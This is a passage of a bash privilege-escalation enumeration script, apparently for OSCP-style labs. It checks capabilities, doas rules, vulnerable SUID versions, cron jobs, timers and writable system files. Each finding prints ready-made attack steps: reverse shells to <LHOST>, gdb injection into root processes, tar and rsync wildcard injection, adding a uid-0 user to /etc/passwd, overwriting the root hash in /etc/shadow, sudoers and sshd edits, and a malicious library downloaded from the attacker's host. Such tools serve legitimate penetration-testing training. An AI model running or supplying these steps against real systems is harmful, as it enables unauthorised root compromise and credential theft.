                *cap_sys_ptrace*) add_finding "P3_CAPS" "CAP_SYS_PTRACE" "HIGH" 83 "$capfile = $caps" "Attach to any process" "# === CAP_SYS_PTRACE -> root ===\n# Attach to any root process and make it run code via gdb call system().\n#   ps -eo pid,user,comm | awk '\$2==\"root\"{print}'      # pick a stable root PID\n# VARIANT B (persistent SUID bash):\n#   gdb -p <ROOT_PID> -batch -ex 'call (int)system(\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\")' -ex detach -ex quit\n#   then:  /tmp/rootbash -p\n# VARIANT A (reverse shell, nc -lvnp <LPORT>):\n#   echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' > /tmp/r.sh\n#   gdb -p <ROOT_PID> -batch -ex 'call (int)system(\"bash /tmp/r.sh\")' -ex detach -ex quit\n# (needs gdb; /proc/sys/kernel/yama/ptrace_scope must be 0, else use a ptrace shellcode-inject PoC)" ;;
                *cap_net_raw*) add_finding "P3_CAPS" "CAP_NET_RAW" "MEDIUM" 60 "$capfile = $caps" "Raw socket access" \
                    "# DETECTION: getcap -r / 2>/dev/null | grep cap_net_raw\n#\n# METHOD A -- Sniff credentials:\n#   [TARGET] $capfile   (if tcpdump: tcpdump -i any -w /tmp/capture.pcap)\n#   [KALI] scp user@<TARGET>:/tmp/capture.pcap .\n#   [KALI] wireshark capture.pcap   (look for HTTP POST, FTP, SMTP passwords)\n#\n# NEXT STEPS: analyze captured traffic for cleartext credentials" ;;
            esac
        done < <(_hpe_timeout 30 getcap -r / 2>/dev/null)
    else
        track_gap "P3: getcap not found — skipping capability check"
    fi
}


# ==============================================================================
# P3C: DOAS CONFIGURATION
# ------------------------------------------------------------------------------
# Parses doas.conf (OpenBSD doas, also packaged on Linux — OSCP boxes such as
# "Sustah" use it). Each `permit` rule is parsed, options (nopass/keepenv/...)
# detected, the target user resolved (doas defaults to root when no `as` clause
# is present), and any `cmd <binary>` cross-referenced against the existing
# GTFOBins database via the "sudo" method (doas abuse mirrors sudo abuse).
# ==============================================================================
enum_doas() {
    write_section "P3C: DOAS CONFIGURATION"
    check_budget || return 0

    # Only relevant if doas is actually installed.
    command -v doas >/dev/null 2>&1 || return 0

    # Find a readable doas.conf.
    local doas_conf=""
    local cf
    for cf in /etc/doas.conf /usr/local/etc/doas.conf; do
        [ -r "$cf" ] && doas_conf="$cf" && break
    done
    if [ -z "$doas_conf" ]; then
        track_gap "P3C: doas present but no readable doas.conf found"
        return 0
    fi

    write_track "doas.conf found: $doas_conf"

    local line
    while IFS= read -r line || [ -n "$line" ]; do
        check_budget || return 0

        # Strip inline comments, trim whitespace.
        line="${line%%#*}"
        line="$(printf '%s' "$line" | xargs 2>/dev/null)"
        [ -z "$line" ] && continue

        # Only interested in rule lines.
        case "$line" in
            permit*|deny*) : ;;
            *) continue ;;
        esac

        # Tokenise the rule.
        local -a toks=()
        read -r -a toks <<< "$line"
        local n="${#toks[@]}"
        [ "$n" -lt 2 ] && continue

        local action="${toks[0]}"
        # deny rules revoke access — not an escalation vector, skip.
        [ "$action" = "deny" ] && continue

        # Rule grammar:
        #   permit [options] identity [as target] [cmd command [args ...]]
        local nopass=0 keepenv=0
        local identity="" target_user="root" cmd=""
        local i=1

        # 1) consume option keywords
        while [ "$i" -lt "$n" ]; do
            case "${toks[$i]}" in
                nopass)        nopass=1; i=$((i+1)) ;;
                keepenv)       keepenv=1; i=$((i+1)) ;;
                nolog|persist) i=$((i+1)) ;;
                setenv)
                    # setenv { ... } — skip up to and including the closing brace
                    i=$((i+1))
                    while [ "$i" -lt "$n" ]; do
                        case "${toks[$i]}" in
                            *'}'*) i=$((i+1)); break ;;
                        esac
                        i=$((i+1))
                    done
                    ;;
                *) break ;;
            esac
        done

        # 2) identity (user, or :group)
        if [ "$i" -lt "$n" ]; then
            identity="${toks[$i]}"
            i=$((i+1))
        fi
        [ -z "$identity" ] && continue

        # 3) optional "as <target>"
        if [ "$i" -lt "$n" ] && [ "${toks[$i]}" = "as" ]; then
            i=$((i+1))
            [ "$i" -lt "$n" ] && { target_user="${toks[$i]}"; i=$((i+1)); }
        fi

        # 4) optional "cmd <binary>"
        if [ "$i" -lt "$n" ] && [ "${toks[$i]}" = "cmd" ]; then
            i=$((i+1))
            [ "$i" -lt "$n" ] && cmd="${toks[$i]}"
        fi

        local as_root=0
        [ "$target_user" = "root" ] && as_root=1

        # keepenv widens the attack surface (env-based hijacks like LD_PRELOAD).
        [ "$keepenv" -eq 1 ] && write_track "doas rule for '$identity' uses keepenv (env preserved — LD_PRELOAD/LD_LIBRARY_PATH surface)"

        # Cross-reference the allowed command with GTFOBins (sudo method).
        local gtfo="" g_cmd="" g_class="" binbase="" binnorm="" doas_cmd=""
        if [ -n "$cmd" ]; then
            case "$cmd" in
                /*) binbase="$(_hpe_basename "$cmd")" ;;
                *)  binbase="$cmd" ;;
            esac
            if [ -n "$binbase" ]; then
                gtfo="$(gtfobins_lookup "$binbase" sudo 2>/dev/null | head -1)"
                if [ -z "$gtfo" ]; then
                    binnorm="$(_hpe_strip_version "$binbase")"
                    [ "$binnorm" != "$binbase" ] && gtfo="$(gtfobins_lookup "$binnorm" sudo 2>/dev/null | head -1)"
                fi
                if [ -n "$gtfo" ]; then
                    g_cmd="$(_hpe_gtfo_cmd "$gtfo")"
                    g_class="$(_hpe_gtfo_class "$gtfo")"
                    # The GTFOBins command is written for sudo; doas is equivalent.
                    doas_cmd="${g_cmd//sudo /doas }"
                fi
            fi
        fi

        # ---- Scoring ----
        if [ "$nopass" -eq 1 ] && [ "$as_root" -eq 1 ]; then
            if [ -z "$cmd" ]; then
                # No command restriction + nopass + root == passwordless root, any command.
                add_finding "P3C" "DOAS_NOPASS_ROOT_ALL" "CRITICAL" 97 \
                    "doas permit nopass '$identity' as root (ANY command)" \
                    "Passwordless doas to root with no command restriction — trivial root shell." \
                    "# doas /bin/sh\n# doas -u root /bin/bash -p"
            elif [ -n "$gtfo" ]; then
                # nopass + root + GTFOBins match == CRITICAL.
                add_finding "P3C" "DOAS_NOPASS_GTFO" "CRITICAL" 97 \
                    "doas permit nopass '$identity' as root cmd $binbase ($g_class, GTFOBins)" \
                    "Passwordless doas of a GTFOBins binary — spawns a root shell with no password." \
                    "# $doas_cmd\n# (doas runs '$cmd' as root, no password required)"
            else
                # nopass + root + no GTFOBins entry == HIGH.
                add_finding "P3C" "DOAS_NOPASS_ROOT" "HIGH" 85 \
                    "doas permit nopass '$identity' as root cmd $cmd (no GTFOBins entry)" \
                    "Passwordless root-run binary not in GTFOBins — inspect for manual abuse (flags, config, LD_*)." \
                    "# doas $cmd\n# strings \$(command -v $binbase) | grep -iE 'system|exec|/bin/'\n# Check GTFOBins manually for $binbase"
            fi
        elif [ "$as_root" -eq 1 ]; then
            # Password required but grants root == MEDIUM (reusable if password known).
            local xref
            if [ -n "$doas_cmd" ]; then
                xref="# $doas_cmd  (password required)"
            elif [ -n "$cmd" ]; then
                xref="# doas $cmd  (password required)"
            else
                xref="# doas /bin/sh  (password required)"
            fi
            add_finding "P3C" "DOAS_PASSWD_ROOT" "MEDIUM" 70 \
                "doas (password required) '$identity' as root${cmd:+ cmd $cmd}${gtfo:+ [GTFOBins]}" \
                "doas grants root to '$identity' after a password prompt — usable once the account password is recovered." \
                "$xref"
        fi
    done < "$doas_conf"

    # doas.conf itself writable == trivially add a nopass-root rule.
    if [ -w "$doas_conf" ]; then
        add_finding "P3C" "DOAS_CONF_WRITABLE" "CRITICAL" 96 \
            "$doas_conf is WRITABLE" \
            "A writable doas.conf lets you append a passwordless root rule for your own user." \
            "# echo 'permit nopass ${_HPE_USER:-<USER>} as root' >> $doas_conf\n# doas /bin/sh"
    fi
}

# ==============================================================================
# P3D: SUID BINARY VERSION CVE CHECK
# ------------------------------------------------------------------------------
# For non-GTFOBins SUID binaries, check the binary VERSION against a database of
# known local-root CVEs (real OSCP vectors: BoardLight/enlightenment, screen
# 4.5.0, chkrootkit, exim, logrotate, snap-confine, ...). READ-ONLY: versions
# are queried, exploit steps are commented operator guidance only.
# ==============================================================================
enum_suid_cve_versions() {
    write_section "P3D: SUID BINARY VERSION CVE CHECK"
    check_budget || return 0

    local f fbase ver
    while IFS= read -r f; do
        [ -z "$f" ] && continue
        [[ -L "$f" ]] && continue
        [ -e "$f" ] || continue
        check_budget || return 0
        fbase="${f##*/}"

        case "$fbase" in
            screen)
                # Screen 4.5.0 — CVE-2017-5618 — SUID screen creates /etc/ld.so.preload as root
                ver="$("$f" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)"
                if [ "$ver" = "4.5.0" ]; then
                    add_finding "P3D" "SUID_CVE_SCREEN" 94 "SUID screen 4.5.0 (CVE-2017-5618)" \
                        "Detection: $f --version = $ver | SUID screen 4.5.0 creates /etc/ld.so.preload as root" \
                        "# OPERATOR CMD (reference only):\n# searchsploit screen 4.5.0\n# The exploit writes to /etc/ld.so.preload via the screenrc logfile trick"
                fi
                ;;
            enlightenment|enlightenment_sys)
                # Enlightenment < 0.25.4 — CVE-2022-37706 (BoardLight)
                ver="$("$f" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)"
                [ -z "$ver" ] && ver="$(dpkg -l 2>/dev/null | awk '/enlightenment/{print $3}' | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)"
                [ -z "$ver" ] && command -v rpm >/dev/null 2>&1 && ver="$(rpm -q enlightenment 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)"
                if [ -n "$ver" ] && ver_lt "$ver" "0.25.4"; then
                    add_finding "P3D" "SUID_CVE_ENLIGHTENMENT" 94 "SUID enlightenment $ver (CVE-2022-37706)" \
                        "Detection: $f version $ver < 0.25.4 | enlightenment_sys SUID abused via /tmp/net path handling" \
                        "# CVE-2022-37706: mkdir -p /tmp/net; ln -s /dev/../tmp/;/tmp/net\n# Exploit: github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit"
                elif [ -z "$ver" ]; then
                    add_finding "P3D" "SUID_CVE_ENLIGHTENMENT" "INVESTIGATE" 70 "SUID enlightenment (version unknown — check CVE-2022-37706)" \
                        "Detection: SUID enlightenment present, version not resolved | vulnerable if < 0.25.4" \
                        "# enlightenment --version ; dpkg -l enlightenment\n# Exploit: github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit"
                fi
                ;;
            chkrootkit)
                # chkrootkit < 0.50 — CVE-2014-0476 (EDB 33899)
                ver="$("$f" -V 2>/dev/null | grep -oE '[0-9]+\.[0-9]+' | head -1)"
                if [ -n "$ver" ]; then
                    add_finding "P3D" "SUID_CVE_CHKROOTKIT" 92 "chkrootkit $ver (check CVE-2014-0476)" \
                        "Detection: chkrootkit -V = $ver | Versions < 0.50 execute /tmp/update as root" \
                        "# echo '#!/bin/bash' > /tmp/update\n# echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /tmp/update\n# chmod +x /tmp/update\n# Wait for the root cron to run chkrootkit, then /tmp/rootbash -p"
                fi
                ;;
            exim|exim4)
                # Exim < 4.87 — CVE-2016-1531 local root (SUID perl_startup)
                ver="$("$f" --version 2>/dev/null | grep -oiE 'Exim version [0-9.]+' | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -1)"
                if [ -n "$ver" ] && ver_lt "$ver" "4.87"; then
                    add_finding "P3D" "SUID_CVE_EXIM" 90 "SUID exim $ver (CVE-2016-1531, < 4.87)" \
                        "Detection: $f --version = $ver | SUID exim < 4.87 honours PERL5LIB/PERL5OPT for local root" \
                        "# CVE-2016-1531: searchsploit exim 4.87\n# Craft a perl module loaded via PERL5LIB, then: $f -ps"
                elif [ -n "$ver" ]; then
                    write_track "P3D: SUID exim $ver present (>= 4.87, CVE-2016-1531 not applicable)"
                fi
                ;;
            at)
                # at 3.1.x — historical SUID race conditions; flag for manual review
                ver="$("$f" -V 2>&1 | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -1)"
                if [ -n "$ver" ]; then
                    add_finding "P3D" "SUID_AT_VERSION" "INVESTIGATE" 55 "SUID at $ver (review for known races)" \
                        "Detection: $f -V = $ver | older 'at' builds have had SUID race/spool issues" \
                        "# searchsploit at $ver\n# Inspect /var/spool/cron/atjobs ownership and spool race handling"
                fi
                ;;
            snap-confine)
                # snap-confine — CVE-2022-3328 (race, chained with CVE-2021-44731 / Dirty Sock lineage)
                ver=""
                command -v snap >/dev/null 2>&1 && ver="$(snap version 2>/dev/null | awk '/^snapd/{print $2}' | head -1)"
                add_finding "P3D" "SUID_CVE_SNAP_CONFINE" "INVESTIGATE" 72 "SUID snap-confine present${ver:+ (snapd $ver)} (check CVE-2022-3328)" \
                    "Detection: SUID snap-confine found${ver:+, snapd $ver} | race condition in snap-confine mount handling" \
                    "# CVE-2022-3328: chained with CVE-2021-44731\n# Exploit: github.com/Wtianxiang/CVE-2022-3328 (requires multipathd present)"
                ;;
            logrotate)
                # logrotate 3.8.x–3.15.x — logrotten race condition
                ver="$(logrotate --version 2>&1 | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)"
                if [ -n "$ver" ] && ! ver_lt "$ver" "3.8.0" && ver_lt "$ver" "3.15.1"; then
                    add_finding "P3D" "SUID_CVE_LOGROTATE" "INVESTIGATE" 68 "SUID logrotate $ver (logrotten race, 3.8.x–3.15.x)" \
                        "Detection: logrotate --version = $ver | race between rename and create when rotating a user-writable log" \
                        "# logrotten: github.com/whotwagner/logrotten\n# Requires a logrotate-managed log directory you can write to"
                fi
                ;;
            polkit-agent-helper-1|pkexec)
                # Already covered by P1 PwnKit / P3 SUID pkexec — skip to avoid duplicates.
                :
                ;;
            passwd)
                # passwd is normally safe; flag only if NOT owned by root (unusual).
                local owner
                owner="$(stat -c '%u' "$f" 2>/dev/null)"
                [ -n "$owner" ] && [ "$owner" != "0" ] && \
                    add_finding "P3D" "SUID_PASSWD_NONROOT" 85 "SUID passwd NOT owned by root (uid=$owner)" \
                        "Detection: stat -c '%u' $f = $owner | a SUID passwd owned by a non-root uid is highly unusual" \
                        "# Unusual — investigate: ls -l $f ; the binary runs with the owner's privileges, not root"
                ;;
        esac
    done < <(_hpe_timeout 60 find / -xdev -type f ! -type l -perm -4000 2>/dev/null)

    # Root-run cron/process vector: chkrootkit (Nineveh) even when not SUID.
    check_budget || return 0
    if command -v chkrootkit >/dev/null 2>&1; then
        local ckver
        ckver="$(chkrootkit -V 2>/dev/null | grep -oE '[0-9]+\.[0-9]+' | head -1)"
        if grep -rsq 'chkrootkit' /etc/cron* /var/spool/cron 2>/dev/null; then
            add_finding "P3D" "CRON_CHKROOTKIT_VULN" 93 "chkrootkit ${ckver:-unknown} in root cron (CVE-2014-0476)" \
                "Detection: chkrootkit referenced in cron + version ${ckver:-unknown} | versions < 0.50 run /tmp/update as root" \
                "# If version < 0.50:\n# echo '#!/bin/bash' > /tmp/update\n# echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /tmp/update\n# chmod +x /tmp/update\n# Wait for the root cron, then: /tmp/rootbash -p"
        fi
    fi
}


# ==============================================================================
# P4: CRON JOBS + TIMERS
# ==============================================================================
_hpe_analyse_cron_cmd() {
    local cmd="$1" src="$2"
    [ -z "$cmd" ] && return 0
    # Detect working directory from "cd /path &&" before the tar command
    local _cron_workdir=""
    if printf '%s\n' "$cmd" | grep -qE 'cd[[:space:]]+/'; then
        _cron_workdir="$(printf '%s\n' "$cmd" | grep -oE 'cd[[:space:]]+/[^[:space:];&|"'"'"']*' | head -1 | awk '{print $2}')"
    fi
    printf '%s\n' "$cmd" | grep -Eq '\btar\b.*\*' && \
        add_finding "P4_CRON" "CRON_TAR_WILDCARD" "CRITICAL" 94 "tar wildcard in cron ($src)${_cron_workdir:+ [workdir: $_cron_workdir]}" \
            "tar interprets filenames starting with -- as options. Create checkpoint files in the working directory where * expands." \
            "# --- VARIANT A: reverse shell (listener: nc -lvnp <LPORT>) ---\n# cd ${_cron_workdir:-/path/where/tar/runs}\n# echo '#!/bin/bash' > shell.sh\n# echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> shell.sh\n# chmod +x shell.sh\n# touch -- '--checkpoint=1'\n# touch -- '--checkpoint-action=exec=sh shell.sh'\n# On Kali: nc -lvnp <LPORT>   # wait for cron to fire\n# --- VARIANT B: SUID bash ---\n# cd ${_cron_workdir:-/path/where/tar/runs}\n# echo '#!/bin/bash' > shell.sh\n# echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> shell.sh\n# chmod +x shell.sh\n# touch -- '--checkpoint=1'\n# touch -- '--checkpoint-action=exec=sh shell.sh'\n# Wait for cron, then: /tmp/rootbash -p   # -> euid=0(root)\n#\n# If the cron job runs a binary that processes user-controlled files:\n# [TARGET] <BINARY> --version        (check for known CVEs)\n# Common vulnerable versions:\n#   exiftool < 12.24  -> CVE-2021-22204 (DjVu RCE)\n#   imagemagick < 7.0.10 -> CVE-2020-29599 (shell injection)\n#   ghostscript < 9.50 -> CVE-2019-6116 (sandbox escape)\n#   ffmpeg < 4.4 -> CVE-2021-38114 (info leak)"
    printf '%s\n' "$cmd" | grep -Eq '\brsync\b.*\*' && \
        add_finding "P4_CRON" "CRON_RSYNC_WILDCARD" "CRITICAL" 90 "rsync wildcard in cron ($src)${_cron_workdir:+ [workdir: $_cron_workdir]}" \
            "rsync treats filenames starting with - as options. The -e flag specifies a remote shell command." \
            "# --- VARIANT A: reverse shell ---\n# cd ${_cron_workdir:-/path/where/rsync/runs}\n# echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' > shell.sh\n# chmod +x shell.sh\n# touch -- '-e sh shell.sh'\n# On Kali: nc -lvnp <LPORT>\n# --- VARIANT B: SUID bash ---\n# cd ${_cron_workdir:-/path/where/rsync/runs}\n# echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > shell.sh\n# chmod +x shell.sh\n# touch -- '-e sh shell.sh'\n# Wait, then: /tmp/rootbash -p"
    local tok
    for tok in $cmd; do
        case "$tok" in /*)
            if [ -f "$tok" ] && [ -w "$tok" ]; then
                add_finding "P4_CRON" "WRITABLE_CRON_SCRIPT" "CRITICAL" 96 "Writable cron target ($src): $tok" \
                    "Append reverse shell" "# echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> '$tok'\n#\n# If the cron job runs a binary that processes user-controlled files:\n# [TARGET] <BINARY> --version        (check for known CVEs)\n# Common vulnerable versions:\n#   exiftool < 12.24  -> CVE-2021-22204 (DjVu RCE)\n#   imagemagick < 7.0.10 -> CVE-2020-29599 (shell injection)\n#   ghostscript < 9.50 -> CVE-2019-6116 (sandbox escape)\n#   ffmpeg < 4.4 -> CVE-2021-38114 (info leak)"
            elif [ -f "$tok" ] && [ -d "$(dirname "$tok")" ] && [ -w "$(dirname "$tok")" ]; then
                add_finding "P4_CRON" "CRON_WRITABLE_DIR" "HIGH" 85 "Writable dir of cron target ($src): $(dirname "$tok")" \
                    "Directory writable, may replace script" "# rm -f '$tok'; printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > '$tok'; chmod +x '$tok'"
            fi
        ;; esac
    done
}

enum_cron_timers() {
    write_section "P4: CRON JOBS + TIMERS"
    check_budget || return 0

    local cf body
    for cf in /etc/crontab /etc/cron.d/*; do
        [ -r "$cf" ] || continue
        body="$(cat "$cf" 2>/dev/null)"
        [ -w "$cf" ] && add_finding "P4_CRON" "CRON_FILE_WRITABLE" "CRITICAL" 95 "Writable cron file: $cf" \
            "Add a root cron line" "# echo '* * * * * root bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> '$cf'"
        while IFS= read -r line; do
            printf '%s\n' "$line" | grep -Eq '^[[:space:]]*#|^[[:space:]]*$|^[[:space:]]*[A-Z_]+=' && continue
            _hpe_analyse_cron_cmd "$line" "$cf"
        done <<< "$body"
    done

    local ucron; ucron="$(crontab -l 2>/dev/null)"
    [ -n "$ucron" ] && while IFS= read -r line; do
        printf '%s\n' "$line" | grep -Eq '^[[:space:]]*#|^[[:space:]]*$' && continue
        _hpe_analyse_cron_cmd "$line" "crontab -l"
    done <<< "$ucron"

    check_budget || return 0
    if command -v systemctl >/dev/null 2>&1; then
        local t unit unitfile execpath
        while IFS= read -r t; do
            [ -z "$t" ] && continue
            unit="${t%.timer}.service"
            unitfile="$(systemctl show -p FragmentPath "$unit" 2>/dev/null | cut -d= -f2)"
            [ -n "$unitfile" ] && [ -f "$unitfile" ] && [ -w "$unitfile" ] && \
                add_finding "P4_TIMER" "TIMER_UNIT_WRITABLE" "CRITICAL" 95 "Writable unit for timer $t: $unitfile" \
                    "Edit ExecStart" "# Edit ExecStart= in '$unitfile' to your payload"
            execpath="$(systemctl show -p ExecStart "$unit" 2>/dev/null | grep -Eo 'path=[^ ;]+' | head -1 | cut -d= -f2)"
            [ -n "$execpath" ] && [ -f "$execpath" ] && [ -w "$execpath" ] && \
                add_finding "P4_TIMER" "TIMER_EXEC_WRITABLE" "CRITICAL" 95 "Writable ExecStart for timer $t: $execpath" \
                    "Overwrite timer script" "# printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > '$execpath'"
        done < <(systemctl list-timers --all --no-legend --no-pager 2>/dev/null | awk '{print $NF}' | grep -E '\.timer$')
    fi
}

# ==============================================================================
# P4b: CRON DIRECTORY WRITABILITY
# ==============================================================================
check_cron_dir_writable() {
    check_budget || return 0
    local d
    for d in /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly; do
        [ -d "$d" ] && [ -w "$d" ] && add_finding "P4" "CRON_DIR_WRITABLE" 93 "$d is writable" \
            "Drop a job in this periodic cron directory" \
            "# printf '* * * * * root bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > '$d/rootshell'; chmod +x '$d/rootshell'"
    done
}

enum_writable_files() {
    write_section "P5: WRITABLE FILES + DIRECTORIES"
    check_budget || return 0

    local cf meta mode uid gid uname gname ftype ww gw
    for cf in /etc/passwd /etc/shadow /etc/sudoers /etc/crontab /etc/ld.so.conf; do
        if meta="$(check_writable_with_meta "$cf")"; then
            IFS='|' read -r mode uid gid uname gname ftype ww gw <<< "$meta"
            write_sniff "$cf  mode=$mode owner=$uname($uid):$gname($gid)"
        fi
    done

    [ -w /etc/passwd ]  && add_finding "P5" "WRITABLE_ETC_PASSWD" "CRITICAL" 99 "/etc/passwd writable" "Append uid=0 account" "# =========================================================\n# METHOD A -- APPEND UID-0 USER (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] openssl passwd -1 password\n#          (note the hash output)\n# [TARGET] echo 'hacker:<HASH>:0:0::/root:/bin/bash' >> /etc/passwd\n# [TARGET] su hacker    # password: password\n#\n# =========================================================\n# METHOD B -- PERSISTENT SUID BASH\n# =========================================================\n# [TARGET] echo 'suiduser:\$(openssl passwd -1 pass):0:0::/root:/bin/bash' >> /etc/passwd\n# [TARGET] su suiduser -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n# [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   - whoami / id (confirm uid=0)\n#   - cat /root/proof.txt"
    [ -w /etc/sudoers ] && add_finding "P5" "WRITABLE_SUDOERS" "CRITICAL" 97 "/etc/sudoers writable" "Grant NOPASSWD root" "# =========================================================\n# === METHOD A -- Grant NOPASSWD root (FASTEST) ===\n# =========================================================\n# [TARGET] echo '$_HPE_USER ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n# [TARGET] sudo su -\n# =========================================================\n# === METHOD B -- Targeted command escalation ===\n# =========================================================\n# [TARGET] echo '$_HPE_USER ALL=(ALL) NOPASSWD: /bin/bash' >> /etc/sudoers\n# [TARGET] sudo /bin/bash\n# =========================================================\n# NEXT STEPS: whoami, cat /root/proof.txt"
    [ -w /etc/crontab ] && add_finding "P5" "WRITABLE_CRONTAB" "CRITICAL" 96 "/etc/crontab writable" "Add root cron" "# =========================================================\n# METHOD A -- REVERSE SHELL VIA ROOT CRON (TRY FIRST)\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] echo '* * * * * root bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> /etc/crontab\n#          (wait up to 60s for cron to fire)\n#\n# =========================================================\n# METHOD B -- SUID BASH VIA ROOT CRON (NO CALLBACK)\n# =========================================================\n# [TARGET] echo '* * * * * root cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /etc/crontab\n#          (wait up to 60s)\n# [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    [ -w /etc/ld.so.conf ] && add_finding "P5" "WRITABLE_LD_SO_CONF" "HIGH" 85 "/etc/ld.so.conf writable" "Shared library hijack" "# =========================================================\n# METHOD A -- SHARED LIBRARY HIJACK (TRY FIRST)\n# =========================================================\n# [KALI]   cat > evil.c <<EOFLIB\n#          #include <stdio.h>\n#          #include <unistd.h>\n#          void _init() { setuid(0); system(\"/bin/bash -p\"); }\n#          EOFLIB\n# [KALI]   gcc -fPIC -shared -nostartfiles -o evil.so evil.c\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/evil.so -O /tmp/evil.so\n# [TARGET] echo '/tmp' >> /etc/ld.so.conf\n# [TARGET] ldconfig    # (if permitted, or wait for root to run it)\n#          Then run any SUID binary to trigger the .so load\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"

    # Enhanced /etc/shadow
    if meta="$(check_writable_with_meta /etc/shadow)"; then
        IFS='|' read -r mode uid gid uname gname ftype ww gw <<< "$meta"
        local sbits=$((8#$mode))
        if [ -w /etc/shadow ] || (( sbits & 2 )); then
            add_finding "P5" "WRITABLE_ETC_SHADOW" "CRITICAL" 98 "/etc/shadow writable (mode=$mode)" "Replace root hash" \
                "# =========================================================\n# METHOD A -- REPLACE ROOT HASH (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] NEWHASH=$(openssl passwd -6 password)\n# [TARGET] sed -i \"s#^root:[^:]*:#root:${NEWHASH}:#\" /etc/shadow\n# [TARGET] su root    # password: password\n#\n# =========================================================\n# METHOD B -- CRACK EXISTING + REPLACE (STEALTHIER)\n# =========================================================\n# [TARGET] cat /etc/shadow > /tmp/shadow.bak\n# [KALI]   hashcat -m 1800 shadow.hashes rockyou.txt\n#          (or john --wordlist=rockyou.txt shadow.hashes)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
        fi
        (( sbits & 4 )) && add_finding "P5" "SHADOW_WORLD_READABLE" "CRITICAL" 98 "/etc/shadow world-readable (mode=$mode)" \
            "All hashes exposed" "# =========================================================\n# METHOD A -- EXFIL + CRACK HASHES (TRY FIRST)\n# =========================================================\n# [TARGET] cat /etc/shadow\n# [TARGET] cat /etc/passwd\n# [KALI]   unshadow passwd shadow > combined.txt\n# [KALI]   john combined.txt --wordlist=rockyou.txt\n#          (or hashcat -m 1800 shadow.hashes rockyou.txt)\n#\n# =========================================================\n# METHOD B -- TARGETED ROOT HASH ONLY\n# =========================================================\n# [TARGET] grep ^root /etc/shadow | cut -d: -f2 > /tmp/roothash\n# [KALI]   hashcat -m 1800 roothash rockyou.txt\n#\n# NEXT STEPS:\n#   - su root (with cracked password)\n#   - cat /root/proof.txt"
        (( sbits & 32 )) && [[ "$gname" != "shadow" && "$gname" != "root" ]] && \
            add_finding "P5" "SHADOW_GROUP_READABLE" "HIGH" 85 "/etc/shadow group-readable by '$gname'" \
                "Non-standard group can read hashes" "# getent group $gname"
    fi

    # sshd_config in P5
    local sshd_cfg="/etc/ssh/sshd_config"
    if [ -w "$sshd_cfg" ]; then
        add_finding "P5" "SSHD_CONFIG_WRITABLE" "CRITICAL" 90 "$sshd_cfg writable" \
            "Enable password/root login or add AuthorizedKeysFile" \
            "# =========================================================\n# METHOD A -- ENABLE ROOT LOGIN (TRY FIRST)\n# =========================================================\n# [TARGET] echo 'PermitRootLogin yes' >> $sshd_cfg\n# [TARGET] echo 'PasswordAuthentication yes' >> $sshd_cfg\n# [TARGET] systemctl restart sshd  (or: service ssh restart)\n# [KALI]   ssh root@<TARGET>  (use known/cracked password)\n#\n# =========================================================\n# METHOD B -- INJECT AUTHORIZED KEY\n# =========================================================\n# [KALI]   ssh-keygen -f /tmp/key -N ''\n# [TARGET] echo 'AuthorizedKeysFile /tmp/authkeys' >> $sshd_cfg\n# [TARGET] echo '<paste /tmp/key.pub>' > /tmp/authkeys\n# [TARGET] systemctl restart sshd\n# [KALI]   ssh -i /tmp/key root@<TARGET>\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    fi

    # Writable .service files
    check_budget || return 0
    local svc
    while IFS= read -r svc; do
        [ -z "$svc" ] && continue
        [ -f "$svc" ] || continue
        # Skip systemd generator output (auto-generated, transient, no payload)
        case "$svc" in */generator/*|*/generator.late/*|*/generator.early/*|/run/systemd/*) continue ;; esac
        # Skip SysV compatibility wrappers
        grep -q "Automatically generated by systemd-sysv-generator" "$svc" 2>/dev/null && continue
        # Only flag units with a real ExecStart
        grep -Eq '^[[:space:]]*ExecStart(Pre|Post)?[[:space:]]*=[[:space:]]*[^[:space:]]' "$svc" 2>/dev/null || continue
        add_finding "P5" "WRITABLE_SERVICE" "CRITICAL" 95 "Writable systemd unit: $svc" "Modify ExecStart" \
